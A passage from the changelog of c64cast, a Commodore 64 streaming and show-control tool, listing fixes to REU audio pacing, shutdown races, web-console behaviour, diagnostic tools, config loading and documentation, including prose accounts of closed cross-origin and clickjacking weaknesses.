  now moves 64 bytes at a time, at the same byte rate.

- **Video audio through the REU pump (`[audio].use_reu_pump`) no longer plays
  slow and flat on `mhires` and `hires` scenes.** The bank-swap that brings up
  each new bitmap frame copied it in pieces too long for the NMI period at the
  12 kHz default (and in one piece on `hires`), so the C64 skipped audio
  samples during every frame, and the pump that refills the audio ring could
  not catch up on the ticks the bank-swap held it off for. On `mhires` the
  sound ran at 0.83 of real time; it now runs at about 0.98.

- **REU-pumped mic audio no longer jumps every few seconds.** With
  `[audio].use_reu_pump`, the C64-side pump fed the audio ring at the nominal
  rate while the reader lost ticks to video DMA, so the pump lapped it about
  every 12 s under petscii (every 30 to 60 s under mhires), and each lap
  skipped most of a second of audio. The pump's rate now follows the reader,
  steered from the measured ring lead about once a second; the excess input is
  dropped in short crossfaded splices instead, and a rate change the network
  drops is sent again with the next correction. Both mic loops share one read
  of the C64 a second, where they took up to three, since reading an
  Ultimate's memory during playback is what risks wedging it. `[audio].reu_pump_governor` (on by
  default) turns the rate steering off.

- **An RSS ticker keeps curly quotes and accents from a UTF-8 feed served
  without a charset.** A feed sent as `text/xml` with no `charset` used to be
  decoded as Latin-1, so `It’s` scrolled as mojibake; the feed's own XML
  declaration now decides its encoding.

- **A screen left open across the end of a show no longer cuts off the next
  one.** When a show ended while one tab watched the screen and a new show on
  the same machine started with another tab watching, the first tab leaving
  could stop the second tab's screen a few seconds later.

- **A screen stream with no picture ends instead of holding a stream slot for
  good.** Watching the screen of an Ultimate 64 that never sent a frame, or
  one whose show ended while the screen was open, left a server thread waiting
  on that stream after the tab closed; four of those and the console could
  not show any screen again until c64cast restarted. The stream now ends once
  the machine has sent nothing for about four seconds.

- **`scrolling_text` on an `mhires` scene no longer leaves the row blank between
  messages.** Each message was timed for a 40-column row, so on the 20-column
  mhires grid the row sat empty for 20 cells' worth of travel before the next
  message began.

- **Seeking back once a video's sound has run out keeps the picture in step
  with it on the Ultimate Audio sampler.** A seek, resume or A/B loop wrap
  after the audio ended put the picture ahead of the sound by however long the
  audio had been out.

- **`--serve` could leave a background poller running after it shut down.** The
  session supervisor started its `session-reap` poller outside the lock that
  publishes the `running` transition, and `close()` stops that poller once and
  never returns to it — so a build still in flight when `close()` gave up
  waiting came up behind that stop, cleared the stop event and spawned a fresh
  poller with nothing left to stop it, ticking against a closed supervisor for
  the life of the process. The browser screen feed brought its
  `screen-sweeper` thread up the same way, where a watcher that registered a
  moment before `close()` could strand a sweeper of its own, or fail the
  request outright with an `AttributeError` if the close landed between the two
  statements. Both threads now start inside the lock that publishes the state
  they depend on, and neither starts once its owner is closing.

- **Stopping a `--serve` show with `[preview]` on no longer crashes the host.**
  The show's teardown closed the preview window from a background thread,
  which macOS answers by killing the process before the machine is reset. The
  window is now closed only by the main thread that draws it.

- **`--serve` reported success for a run that never served.** uvicorn binds
  on its background thread, not in `ControlServer.start()`, and when the port
  is already in use — a second `--serve` on the same host, the likeliest
  operator error — it calls `sys.exit(1)` *there*: a `SystemExit` that the
  poll thread does not catch and that Python's thread hook discards without a
  record. So the host logged "listening on http://…", printed a login URL,
  autostarted a show on real hardware, parked forever with nothing listening,
  and exited `0` on the eventual Ctrl+C. `start()` now waits for uvicorn to
  confirm the bind before it claims to be listening and answers whether it
  is; `--serve` exits `2` with the reason named, and never advertises,
  banners or autostarts a console that isn't there. (This also reaches the
  WLED device server and the `[control]` plane, which get the error line
  instead of a false claim.)

- **A scene's setup is no longer run again because something else lost a
  write.** The playlist judged whether a setup had landed by whether any
  write on the link had failed meanwhile, so a failed audio or poll-thread
  write during setup re-ran a setup that had gone fine, up to three times.
  It now looks only at the setup's own writes.

- **SHIFT-cycling into a subtune that needs a full relaunch no longer leaves
  the oscilloscope on the previous song.** That path re-runs the player but
  never rebuilt the host emulator, so the scope drew song N-1's waveforms under
  song N's audio and could end the scene early watching the wrong song's
  envelopes decay. Every subtune now also gets the PLAY pre-flight that only
  the first-loaded song used to get — each subtune is its own entry point, so
  song 1 completing said nothing about song 2, and a spinning one was cued
  straight onto the real machine.

- Shutting the host down during a switch left a brand-new session holding the
  machine. `close()` woke the parked switch worker on the very transition it
  was waiting for, the worker claimed a new generation, and the join then
  waited for that build to *finish* — so a Ctrl+C during a console switch
  returned with a session running, the run marker written and the hardware
  held, straight into the force-exit backstop. `close()` is now terminal (a
  start or switch afterward is refused, an in-flight switch bails) and
  re-asserts idle after its join, so a start that squeezed through is still
  torn down.

- **Shutting the web console down left the C64 streaming its screen.** Once a
  browser had watched the picture, the Ultimate went on sending its VIC output
  — ~2.6 MB/s of UDP — at the host that had just exited, until the firmware's
  own 20-second watchdog stopped it. `ScreenFeed.close()` existed for exactly
  this and nothing called it; the host now runs it on the way down, before it
  releases the machines, so the stream ends with the process.

- **A SIGTERM during `--dump-char-rom` or `--calibrate-dac` now leaves the
  machine reset.** It used to end the process at once, skipping the reset after
  a dump and the calibration's restore of the mixer volume and SID models.

- **A SIGTERM while c64cast is starting up now resets the machine.** A `kill`
  or a service manager's stop that arrived before the first scene used to end
  the process at once, leaving the machine's video mode, REU, sampler and
  volume settings changed and the machine never reset. It now unwinds the
  startup the same way Ctrl+C does.

- **Ending a video scene while its stream has stalled no longer crashes
  c64cast.** When a network stream stopped sending mid-playback, the decoder
  thread waited inside FFmpeg for up to 30 seconds. A skip, a stop or the
  scene's own end in that window closed the stream under it, and the whole
  process died of a segmentation fault when the wait ended, mid-DMA. The
  stream is now closed by whichever of the two lets go of it last.

- Smaller supervisor fixes: the log buffer's `tail(limit=0)` returned the
  entire retained tail rather than nothing (`rows[-0:]` is the whole list);
  the reap path and an operator stop spawned worker threads with identical
  names, so a straggler logged by name could not be attributed to either; the
  60-second teardown-wait line was logged on every exit path including the
  ones where no session ever existed; and a length mismatch between configs
  and system names in the after-a-crash safe-state reset dropped a machine
  with nothing logged.

- **`soap` and `fireworks` no longer freeze the picture after the on-C64
  menu closes.** While the menu sits open the playlist holds the frame, and
  the next frame replayed every simulation tick missed in the meantime, a
  stall of seconds after a few minutes open. They now skip ahead instead.

- **`source_alignment_marker` now plays at the right level under a Mahoney DAC
  curve, and `find_marker_in_capture` finds the marker at the effective rate.**
  The chirp was always written as 0-15 volume codes, so with `dac_curve` on it
  played without the filter bits the track's bytes carry; it now goes through
  the active curve. The capture reference held each code for a whole number of
  capture samples, so at the NTSC 12032 Hz rate against a 48 kHz capture it was
  a quarter short and the anchor came out about 18 ms late; it now uses the
  true ratio.

- **An `audio` key on a spectrum overlay is now a config error.** It used to
  replace the audio stream the overlay reads, so the config loaded and the
  overlay failed on its first frame and stayed blank.

- **Stopping a show left the C64 streaming its screen for 20 seconds.** With a
  browser watching the picture, stopping the show from the web console left the
  Ultimate sending its VIC output — ~2.6 MB/s of UDP — until the firmware's own
  watchdog expired. The OFF command *was* attempted, and reached a link the
  teardown had already closed, where the resulting error was swallowed with
  nothing logged. The machine is now told while the link is still up, as the
  last teardown step before it closes, and it is told whether or
  not this host believes anyone is still watching. Sibling of the
  host-shutdown case below, on a different path and not fixed by it.

- **Stopping a show while a MIDI controller floods the control or clock port
  now stops the MIDI readers.** Each reader drained every waiting message
  before checking whether to stop, so a controller sending faster than the
  reader kept up held it in that drain past teardown. The readers now take a
  bounded batch per pass and check for a stop between messages.

- **`[ultimate64].system = "auto"` now detects a PAL C64 behind a TeensyROM+
  or an Ultimate II+.** Those backends have no System Mode to ask, so `auto`
  always became NTSC, and a PAL machine ran with NTSC's frame rate, CPU clock
  and SID PLAY rate while the log said the backend "can't report" its timing.
  `auto` now reads the PAL/NTSC flag the KERNAL sets at `$02A6` on reset, and
  `--doctor` checks an explicit `system` against it. A failed read or a value
  other than 0 or 1 still falls back to NTSC, with a log that says the read
  failed.

- **`system = "ntsc"` selects the NTSC clock in the SID visualizer.** The
  setting is documented and validated as case-insensitive, but the emulator
  compared it against `"NTSC"` exactly, so any lowercase spelling silently got
  the PAL clock — 3.7% off, which also fed the PLAY-rate probe and drifted the
  scope about seven seconds behind the audio over a three-minute tune. The
  spelling is normalized once, where the clock is chosen, for all four scenes
  that build one.

- **A double-fired tap no longer skews the tapped tempo.** A pad that bounced,
  or a console tap sent twice, landed as an extra beat a few milliseconds
  after the real one and pulled the averaged BPM far off (four taps at 120 BPM
  plus one bounce read as 160). A tap closer than one beat at 400 BPM to the
  previous one is now ignored.

- **Teardown could run underneath live playlist threads.** `teardown_session`
  documented itself as safe to call from a `finally:` but never stopped the
  playlists, so any escape that skipped the drain — a thread that failed to
  start, an unexpected exception out of the run loop — closed audio, reset and
  closed the API while a worker was still writing to the machine, which is the
  mid-DMA cut that can wedge it into needing a power cycle. It now sets the
  stop flag and drains the threads first (a no-op on the normal path), and the
  thread list is populated as each thread starts so a partial failure is still
  visible to teardown.

- **A TeensyROM+ command that fails part way no longer throws the link out of
  step.** A write whose send was cut short by a link error left the firmware
  waiting for the rest of it, so the next command's bytes landed in C64 memory
  as that write's payload, and a reply that arrived after the client gave up
  on it was read by the next command, leaving every later read a reply behind.
  The command after any such failure now waits for the firmware to give up and
  finish replying first: about 2 s when it follows the failure at once, and
  well under a second on a link that has stopped answering.

- **A TeensyROM+ slicing its writes no longer slows every write
  while the C64 is paused or REU emulation is running.** The firmware refuses
  sliced writes then, and each refusal cost about 0.3 s; every write asked
  again and paid it. A refusal is now remembered: writes go unsliced without
  asking, and the next ask waits 1 s, doubling up to 16 s while the refusals
  continue. Slicing resumes on the first ask after the bus comes free, except
  when the bus was already held at connect under `dma_slicing = "auto"` or
  `"locked"`: the firmware's lock cannot be detected then, so writes stay
  unsliced until c64cast reconnects. While
  writes go unsliced, bitmap + DAC video starts from the unsliced tempo figure
  (0.88 / 0.89) instead of 1.0 or 0.97, and so does an unlocked slice shape
  other than the default 32 bytes / 40 µs, the only one 0.97 was measured at.

- **The console's tempo source reads "midi" again once MIDI clock takes the grid
  back from a tap.** A tap switched the reported source to "internal", and a
  later MIDI Start, Continue or running clock never switched it back, so the
  console kept saying "internal" while the DAW drove the beat.

- **The audio push path's backpressure used the wall clock.** A clock step
  during a run either expired the producer's 200 ms wait instantly, dropping a
  blob that had capacity coming, or parked the decoder thread for the length of
  a backward step; every other deadline in the module is monotonic. A blob
  larger than the whole queue cap could also never satisfy the gate however
  empty the queue got, so it was dropped forever with no diagnostic — an empty
  queue admits it once now.

- **The buffered ASID path no longer drops a new SID chip's first frame.** That
  frame arrives before the chip has an address, and because this path sends
  register *deltas*, discarding it lost the chip's initial ADSR, pulse width and
  control setup for good — while the oscilloscope still showed a
  correctly-configured voice the hardware was not playing. Deltas for a
  not-yet-mapped chip are now carried forward, as the non-buffered path already
  did.

- **An Ultimate no longer piles up `/TEMP/C64CAST_1`, `_2`, `_3` copies.**
  c64cast started its programs through the firmware's REST `run_prg`
  runner, which saves each upload to the device's `/Temp` and never deletes
  it, so each launch after the first in a power cycle saved the same program
  under a new numbered name, and the C64 printed that name while loading. The
  BASIC clear loop, the SID player and `.prg` launches now load straight
  from the DMA connection, and nothing is written to `/Temp`. A `.crt`
  cartridge still goes through the REST runner, so `--doctor` now reports a
  dead REST link as an error only for a launcher that may start one.

- The console page's WebSocket reconnect backs off exponentially (0.5 s to 15 s)
  instead of retrying at a fixed interval forever, and now retries at all after
  a construction failure, where it used to fall back to polling and never try
  the socket again for the life of the page. The WLED device page's copy of the
  same loop gets the same fix — the two had already drifted to different delays
  with no backoff on either.

- The console's addressed-but-no-op writes (a bypass on a layer the scene does
  not have, a knob the current scene cannot resolve, a jump past the end) log one
  debug line each. The page discards every response body, so a pad that did
  nothing mid-set left no evidence on either side of the wire — "the tap reached
  the host and did nothing" and "the tap never arrived" were indistinguishable.

- **The console's picture kept streaming the previous machine on an ensemble
  run.** The screen `<img>` bakes the selected system into its URL and was only
  ever re-pointed by the WATCH button, so tapping another system tab moved every
  control to the new machine and left the old machine's video playing
  underneath, with nothing on the page saying so.

- **The console's state feed did blocking disk and DMA work on the event loop.**
  Both `async def` socket routes called the frame builder and the command
  dispatcher directly: one frame reads the look store and the loop-preset store
  off disk (~3 times a second per connected console), and a border or background
  pick is a DMA write over TCP port 64 that is unboundedly long on a stalled
  link. That loop also serves `/status`, every `/api` route and the MJPEG screen
  stream, so a slow data directory or a stalled machine stalled all of them —
  while the sibling sync route got the threadpool for free and was never
  affected. Both now run off the loop.

- **The console showed a BPM between shows.** With no session running, the page
  stopped the beat pulse but left the tempo number alone, so the sticky header
  read the last show's BPM — or a confident `120` from the page's own
  initializer, before any frame had arrived — above "No session running." It
  reads `--`.

- **The DAC audio clock no longer jumps backward after the audio stalls.** On
  `$D418` DAC audio, when a video's decoder fell behind long enough to leave
  silence in the C64's sound ring and then caught up, the playback position
  stepped back by up to about a quarter of a second, then caught up again.
  A relative seek or an A/B loop mark taken in that moment landed short, and
  the on-screen timecode moved backward. The position now never moves
  backward during a scene.

- **The diag and capture tools pick the HDMI capture device themselves, and
  stop rather than open another camera.** With no device flag they opened cv2
  index 0. When a U64 PAL/NTSC switch dropped the Cam Link off the USB bus,
  the laptop's own camera moved to index 0 and the tools filmed the room
  instead of the C64. With no `--device` and no `C64_DIAG_CAMERA`, a tool now
  opens the one connected camera that looks like an HDMI capture device: a USB
  device whose name matches no webcam, phone or virtual-camera pattern. With
  none or several, it exits listing every camera's name and VID:PID rather
  than opening one. Every tool in
  `scripts/diags/` that captures video, and `scripts/capture_guide_figure.py`,
  now takes the same `--device` (an index, a name substring, or a VID:PID);
  the older `--index`, `--cv2-index` and `--cam` still work.
  `C64_DIAG_CAMERA` takes any of those forms.

- **The diag tools' audio capture no longer falls back to a fixed device.**
  The ffmpeg tools recorded from avfoundation input `:3` whenever the Cam
  Link's name was not found, and `reu_audio_spectrum.py` always did; the
  sounddevice tools defaulted to input 1, and two of them fell back to the
  system default input, which on a laptop is its microphone. With no `-D` and
  no `C64_DIAG_AVF_AUDIO` / `C64_DIAG_SD_AUDIO`, a tool now records from the
  one audio input named like the capture camera (the tool's own `--device`
  where it has one, else the one `C64_DIAG_CAMERA` names, else the
  auto-picked HDMI capture device), and exits listing the
  inputs when none or several match. It looks before it touches the machine.
  `-D` takes an index or a name substring on every audio tool.
  `scripts/diags/vision_tune.py` no longer defaults to the camera named
  "FaceTime": with no `--device` it opens the one connected camera that does
  not look like an HDMI capture device, and exits listing the cameras when
  there is not exactly one.

- **The diag tools' REST memory writes work on Ultimate firmware 3.15.**
  `scripts/diags/_diaglib.py`'s `rest_writemem` sent the bytes in the URL of
  a POST, which firmware 3.15a refuses with HTTP 412 "Expected Body, but got
  none." — and the helper reported that only as a `False` nobody checked, so
  `run_and_capture.py --border-flash` drew no markers and said nothing. It now
  sends a PUT, the form 3.14, 3.15 and the C64 Ultimate's 1.1.0 all accept for
  up to 128 bytes, and a refused write raises with the firmware's error text.
  A failed border flash is printed.

- **The diag tools that run c64cast find their capture device before they
  start it.** `run_and_capture.py`, `doublebuffer_tear_ab.py`,
  `flicker_tear_ab.py`, `menu_inject.py --frames` and `flicker_score_grid.py`
  looked for the camera only once c64cast had booted the C64, so a missing or
  ambiguous capture device failed after the machine had been reset and
  driven, and the tools then reset it again. They now look first and exit in
  seconds without touching the machine.

- **The documented default duration for a waveform scene is now the one the
  code uses: three minutes, not thirty seconds.** A tune with no explicit
  `duration_s` and no song-length database match has run for 180 seconds for a
  long time; the reference guide, the `duration_s` help text, the generated
  scene-type appendix and the JSON schema all said 30, a six-fold error that
  reads as a playback bug when a jukebox holds each tune for three minutes. The
  same help text credited `midi` scenes with song-length resolution they have
  never had. Documented alongside it: a waveform scene can also end *early*,
  six seconds after every voice falls silent, which it has done since the
  silence detector shipped.

- **The documented `duration_s` default was wrong for a quick-playback audio
  file.** The config metadata — which the JSON schema, `--describe` and the
  reference guide's scene-type appendix all render from one string — said
  "everything else = 30s", but a `generative` scene with
  `audio_source = "file"` and no explicit `duration_s` is sized to the decoded
  track, and that is exactly the scene `c64cast tune.mp3` builds. Anyone
  reading the schema to find out why a song kept playing past 30 seconds was
  told the opposite of what the code does. The help and the guide's vocabulary
  chapter now name that case, and say the 30 s fallback applies when the
  container reports no duration.

- **The ensemble master silently discarded six of its own sections.**
  `load_master` applied the master TOML through a hand-written tuple of
  `(section, dataclass)` pairs instead of the shared apply loop, and the two
  had drifted: `[hardware]`, `[teensyrom]`, `[vision]`, `[dsp]`,
  `[audio_features]` and `[wled]` never reached `_apply_section` at all, so
  they produced neither an applied value nor an unknown-key record — no
  warning, no `--doctor` row, nothing. `[hardware]` and `[teensyrom]` are
  *listed as cascading*, so the cascade dutifully ran over a
  `defaults.hardware` nothing had populated: a master `[hardware] backend =
  "teensyrom"` read as nothing while every system in the wall quietly dialed
  the default Ultimate URL. The tuple also ran 3 of the 10 load-time
  validators, so a master `[ultimate64].sid_panning = [99]` was copied into
  every system and failed mid-show when the mixer was configured — exactly
  what that validator's docstring says it exists to prevent. The master now
  goes through `_apply_toml_sections` like any other file, so it inherits
  every validator, the unknown-key hints and the `[color]` handling.
  `[hardware]`, `[teensyrom]`, `[dsp]`, `[audio_features]`, `[vision]` and
  `[wled]` cascade from a master for the first time.

- **The first fast-forward, rewind or jog in a video steps from where it is
  playing.** Before any transport control, a video with a `start_s`, or one
  on the 4-bit DAC with a bitmap display, reported a position short of the
  frame on screen, so that first step jumped backward from it, and the web
  console's scrub bar showed the same short position.

- **The framebuffer kept shadowing every DMA write for a disabled feature.**
  With `[preview]` off and `[recording]` on, a recorder that refused to start
  (a codec/fourcc the platform will not open) left the shadow-memory write
  listener registered for the rest of the run with nothing reading it. It is
  now detached when no consumer survives, and at teardown.

- **The HDMI capture diag tools wait out a capture that returns no frame for a
  moment.** `scripts/diags/hdmi_capture.py` gave up on the first read that
  came back empty, so a capture landing while the HDMI link was settling
  failed and read as a dead capture stick. It now retries for 5 seconds, and
  the error names the likely causes (the HDMI link renegotiating, no signal,
  the device held by another program) and points at
  `c64cast --list-devices`. `menu_inject.py`, `run_and_capture.py` and
  `scripts/capture_guide_figure.py` retry their stills the same way; the
  last two used to drop a failed still silently and now print why.

- **The host stopped its listener before its session, the reverse of the
  documented order.** On a shutdown signal the mDNS record and the HTTP
  server went down first and the session was torn down only after the loop
  returned — so every connected console lost its socket and *then* waited out
  up to a minute of hardware teardown it could no longer watch, which is
  precisely the failure the docstring and the architecture note both said was
  avoided. The session now comes down first on the shutdown path (the
  restart path still replaces only the listener), and a test pins the order
  rather than leaving it to prose.

- The machine-settings INFO line and its banned-table warning fired N+2 times
  on an N-system ensemble (once per system, plus the master defaults and the
  cascade baseline) — the same repetition the unknown-key dedupe exists to
  collapse. Both are now logged once per file state, and the INFO line names
  the tables the layer supplied instead of only a field count, because "(4
  fields)" cannot tell an operator that this is the layer which turned a
  network switch on.

- The master cascade shared mutable values by reference: `hue_corrections`,
  `performance.clips`, `host_sid_chips` and `sid_panning`/`sid_volume` were
  handed to every inheriting system as the *same* list or dict object as the
  master's and each other's, so one system mutating one in place would have
  mutated every system's, invisibly at the config layer. They are deep-copied
  now.

- **The multi-SID architecture note claimed `$DF00` was accepted.** The decoder
  refuses any second/third SID address whose 25-byte register window reaches
  the REU command registers — zeroing those at teardown would point the audio
  ring's DMA at `$0000` — and the same document says so correctly a few
  hundred lines earlier. The multi-SID section now names the carve-out.

- **The Programmer's Reference memory map gives the REU pump's tracker its
  full size.** It listed `$C200` as a three-byte tracker; the tracker is five
  bytes (`$C200-$C204`) and the pump's tick counter follows at `$C205`, so data
  placed at `$C203` from the old table would land on the pump's write head.

- **The reference guide still gave the waveform fallback duration as 30
  seconds.** `WaveformScene` falls back to three minutes when no explicit
  `duration_s` and no song-length database match are available. The config
  help, the schema and the sound chapter were corrected earlier; the
  vocabulary chapter — the page "What Ends a Scene" links to — was not.

- **The REU mic pump ran ~33% slow at the default sample rate.** The C64-side
  pump is paced by CIA #1, whose latch has to be the chunk size times the NMI
  period — a ratio of periods, so it is the same on NTSC and PAL, but it tracks
  `[audio].sample_rate`. The video bring-up derived it from the live NMI latch;
  the mic bring-up wrote a constant whose own definition records it as the
  value for 8 kHz. At the shipped 12 kHz default that asked the pump for 85/128
  of the bytes the NMI drains, so the audio ring under-filled and the NMI
  re-read a lap-old span — the audible stale-data echo the derivation exists to
  prevent. Both paths now share one derivation, one register write and one
  record of what was written, and a latch too large for the two 8-bit registers
  (roughly `sample_rate` below 2 kHz — `nmi_rate_safety` bounds only the fast
  end) is clamped with a warning instead of being silently truncated modulo
  65536 into an arbitrary pump rate.

- **The sampler and the ASID player no longer start over stale REU audio
  after a lossy reconnect.** Their ring prefills (and the sampler's first
  prebuffer write) were sent once and not checked, so a slice lost on the link
  left the previous scene's audio in the ring: the sampler played it until the
  writer caught up, and an ASID ring left at another chip count's slot size
  could misalign the player. They are now confirmed and resent like the REU
  pump's install; an ASID prefill that never lands keeps the buffered player
  off for that activation.

- **The three oscilloscope scenes restore the char-mode `$D018` they claim to.**
  `AsidScene`, `MidiScene` and `WaveformScene` each said they put the default
  `$D018` back for the next scene's char mode and then wrote their own hires
  value (`$18`), leaving the VIC's matrix pointer on the bitmap layout. Harmless
  today because the next scene engages its own display mode — but a false claim
  a maintainer could act on. All three now write `$14` —
  `VIC.D018_CHAR_DEFAULT`, matrix at bank+`$0400` with the bitmap bit clear.

- The `tuned` block of a state frame took two independent snapshots of the
  live-tune record, so a knob turned between them made the change list and the
  pasteable TOML snippet in one frame describe different sets of changes.

- **The Ultimate Audio sampler goes silent during a link outage instead of
  replaying audio it already played.** The sampler loops its REU ring on its
  own, so when the host's writes stopped it played the last lap again and
  again until the link came back, and the gate-off meant to stop it had to
  travel the same dead link. The channel's length register now marks the
  end of the audio the ring holds for the current lap, and the FPGA stops
  there by itself. When the link is back the channel is restarted and the
  sound resumes in step with the picture, however long the outage lasted.

- **The Ultimate Audio sampler sends its audio to the Ultimate in about 40
  writes a second, whatever the source's frame size.** It had sent one write per decoded frame, so audio decoded in
  2.5 ms Opus frames took about 400 writes a second, twice what the link
  can carry. Even after that was fixed, it fell back to one write per frame
  for a moment after every seek, loop wrap or resume, and while a source
  slightly slower than real time, such as a live stream, ran its audio
  buffer low. In the
  other direction, a very large decoded block, such as a low-rate FLAC
  block, was written whole: past the audio buffer and around the ring,
  holding up a seek until it was done. And a write the link failed to
  deliver lost its audio; it is now retried.

- **The web console answers a too-deeply-nested request like any other bad
  one.** The same body sent to the web console's API or the `/perf` command
  route got a 500 and an error traceback in the log instead of a 400, and as a
  frame on either console socket it closed that socket — the console's only
  feed for session state and log lines. Both now treat it as JSON that does not
  decode.

- **The web console's scrub bar no longer jumps to a wrong position for one
  poll around a seek or a resume.** The position was read from two pieces of
  state the seek updates one after the other. A seek or pause that failed
  half way through the audio cut also anchors on one reading of the sound
  card's clock now, instead of two taken a moment apart.

- **The web console's stale-update banner no longer blames PyPI for a check
  nobody ran.** It read "No answer from PyPI since <date> — check its internet
  connection", but the staleness clock falls back to the last *attempt* when
  nothing has ever gone unanswered: on a laptop with no update timer, whose
  last check answered fine months ago, that named a service that was never
  asked and sent the operator after a network fault that did not exist. The
  banner now says what the login MOTD has always said — no check has
  *succeeded* in over N days — since that is the one thing true in both cases.

- **The web console's state feed died under its own log volume.** The
  supervisor's log buffer was read by the push loop with no lock while
  build and teardown workers appended to it, and iterating a `deque` that is
  being appended to — or, at its size cap, evicted from — raises
  `RuntimeError: deque mutated during iteration`. The reader's caller
  handled that as a closed socket at debug level, so the browser's only
  channel for session state and log lines dropped and reconnected exactly
  when the log was busiest: a failing build, which is what the buffer exists
  for. Both readers now snapshot under the handler's own lock.

- **The WLED device page now sends the same hardening headers as the `/perf`
  console.** It went out with no `frame-ancestors` and no `X-Frame-Options` at
  all, which left framing the page as the one cross-site path the `Origin`
  check does not close: a hostile page could frame the device root, overlay a
  decoy, and collect a tap that lands inside the frame as a same-origin
  request. Both pages are assembled by the same helper, so the headers now live
  beside it and cannot diverge again.

- **The WLED Mode 1 websocket now refuses a cross-origin handshake.**
  `POST /json` has always rejected one, but `/ws` — which applies the same
  commands — accepted before checking anything. A WebSocket handshake is
  exempt from CORS entirely, so no preflight stood in the way: any page the
  operator happened to visit could open `ws://<host>:8080/ws` and pause the
  run, jump scenes, sweep live params or write presets. Binding to loopback
  was no defense, since that is the origin such a page reaches most easily.
  The socket is now closed before `accept`, so the handshake fails as an HTTP
  403 rather than as an indistinguishable disconnect, and the check is the
  same `auth.same_origin` the control plane and the `/perf` console use — the
  bridge's own divergent copy of the comparison is gone.

- **The WLED pixel sink's teardown bell is verified before it is trusted, and
  says so when it cannot be opened.** Windows has no native `socketpair`, so
  CPython binds a loopback listener and accepts without checking who connected
  — a local process that won that race owned the bell, and ringing it ended the
  receive thread while the source went on serving its last frame. A pair that
  fails or comes back wrong is now discarded with a warning, instead of
  silently reverting to the slower teardown whose timeout warning this exists
  to prevent.

- **The TeensyROM+ `dma_slicing = "locked"` warning no longer blames the
  firmware for a held bus.** When REU emulation or a pause holds the bus at
  connect, the warning now says so; when c64cast cannot tell a hold from
  firmware without the lock-to-store flag, it names both, and a probe that
  failed outright is reported with its error.

- **Transport presses sent while the show is paused no longer pile up.** Every
  seek or scrub a console or controller sent during a pause was held and then
  run on the first frame after it. Only the newest 64 are kept now, as the clip
  and look pads already did.

- **A loop closed at or before its start point no longer freezes the video.**
  Marking B earlier than A (after seeking back) now loops between the two
  marks, and a B mark at A leaves the loop armed. Before, either one held the
  last picture and re-seeked on every frame until the loop was cleared.
  A loop preset saved that way by an earlier version now plays between its
  marks when recalled, and one saved with B at A loops from A to the end.

- Two `[[performance.clips]]` entries could claim one pad. The loader checked
  `slot` uniqueness but only range-checked `pad`, and
  `midi_control._add_clip_pad_mappings` skips a `(kind, number)` it has already
  bound — so the second clip was simply unfirable, with no message. A repeat is
  now refused, naming both slots. (A collision *across* systems at that call
  site stays deliberate.)

- Two test-isolation defects found while fixing the above, both reaching the
  developer's real `~/.local/share/c64cast/`: one supervisor test wrote and then
  **deleted** the real run marker (the file that tells a `--serve` host its last
  session did not shut down cleanly), and the live-tune tests read the real
  character ROM and cached it process-wide for every other test in the worker.

- `[ultimate64].sid_panning = 0` and `sid_volume = 0` passed validation and
  then silently auto-spread. Both validators opened with a truthiness guard
  meant for the empty list, which also swallowed a falsy *scalar* — and 0 is a
  meaningful value in both vocabularies (Center, and 0 dB), so a user asking
  for centered got `[-3, +3]`, the opposite. The scalar `-3` spelling of the
  same mistake was correctly rejected all along. `[hardware].host_sid_chips`
  had the same guard.

- **`[ultimate64] system = "ntsc"` no longer plays `$D418` DAC audio 3.9%
  fast.** The lowercase spelling was accepted, but the NMI timer compared it
  against `"NTSC"` exactly and fell through to the PAL clock, so an NTSC
  machine ran the 12 kHz default at 12472 Hz — at the live-pipeline overrun
  onset — while pacing and the video clock assumed 12015 Hz. The value is now
  stored in its declared spelling when it loads, and the timer takes its clock
  from the shared `cpu_clock()`.

- **Unplugging the MIDI interface feeding an ASID scene no longer leaves the SID
  droning.** The chip kept whatever notes the last frame had gated sounding
  until the scene ended; c64cast now notices the port is gone within about a
  second, warns, and gates every voice off. Plugged back in, or restarted under
  the same port name, the host is reconnected on its own, with no restart.

- **An unplugged camera no longer freezes on its last frame for good.** A
  webcam scene keeps showing the last frame for about three seconds, then
  black, and goes live again on its own if the camera starts sending again;
  c64cast logs once when it goes and once when it is back. Gesture control
  ignores the held frame, so a hand frozen mid-pinch no longer resumes a paused
  show.

- **Unplugging the keyboard driving a MIDI scene no longer leaves a note
  sounding.** A key held when the controller was unplugged kept its SID voice
  playing until the scene ended; c64cast now notices the port is gone within
  about a second, warns, and releases every voice that was sounding. Plugged
  back in, the keyboard is reconnected on its own and plays on, with no
  restart.

- **The "UP NEXT" card no longer shows stray bitmap bytes after a REU video scene.** When a hires or mhires REU-staged scene's IRQ handler outlived its teardown, a copy it had in flight could land on the card's screen (and, after an mhires scene, its colors) after the card drew them, and those cells stayed wrong for the whole card. The card now waits out such a copy before it draws.

- **In an ensemble, pausing or reloading a system during an "UP NEXT" card
  no longer keeps the audio slot from the other systems.** The slot claimed
  for the announced scene stayed held while the system was paused, after a
  reload to a playlist with no audio-bearing scene, for as long as a
  performance clip launched over the card ran, and after that system's run
  ended. Every way of dropping the card now releases it.

- **`--upgrade` could kill an install partway through and leave a broken
  one.** Every install command ran under a 120-second ceiling, and
  `subprocess.run` SIGKILLs the child when that expires — so a `uv sync
  --all-extras` or `pip install --upgrade c64cast` resolving a release that
  moved an `opencv-python`/PyAV/numpy pin (≈100 MB to download, or a source
  build on a Pi-class host with no matching wheel) was killed while
  replacing `site-packages`, by the one command whose purpose is repairing
  an install, with no flag or variable to raise the limit. The ceiling is
  now an hour and `$C64CAST_UPGRADE_TIMEOUT_S` overrides it (`0` removes it
  entirely); a command that does hit it is sent SIGINT first — the signal
  uv/pip/pipx/git already unwind cleanly from — and killed only if it
  ignores that; and the message says the upgrade may be only partly applied
  and names the variable. The read-only `git status` probe keeps its own
  short timeout, since it mutates nothing.

- `--upgrade` on a source tree with no `.git` — an unpacked release archive,
  which carries the `pyproject.toml` the checkout verdict is read from — now
  says so, instead of reporting "could not be checked (is git on PATH?)" and
  "Commit or stash first" and sending the user off to fix a `PATH` that was
  never the problem in a directory holding no repository. The checkout
  branch also refuses up front when `uv` is missing rather than discovering
  it after `git pull` has already moved the source, which used to leave the
  tree on new code with the old dependency set; and an unverifiable tree now
  gets its own wording rather than borrowing the dirty tree's advice.

- `--upgrade` reported a `uv/tools`-shaped install for a hand-made pip venv
  that merely sat under a directory called `tools` beside one called `uv`
  (likewise `pipx`/`venvs`), and printed the wrong installer's command:
  those segments are now matched as adjacent path components, which is what
  the documentation always said. `--upgrade` also launches the binary
  `shutil.which` resolved rather than handing the unqualified name back to
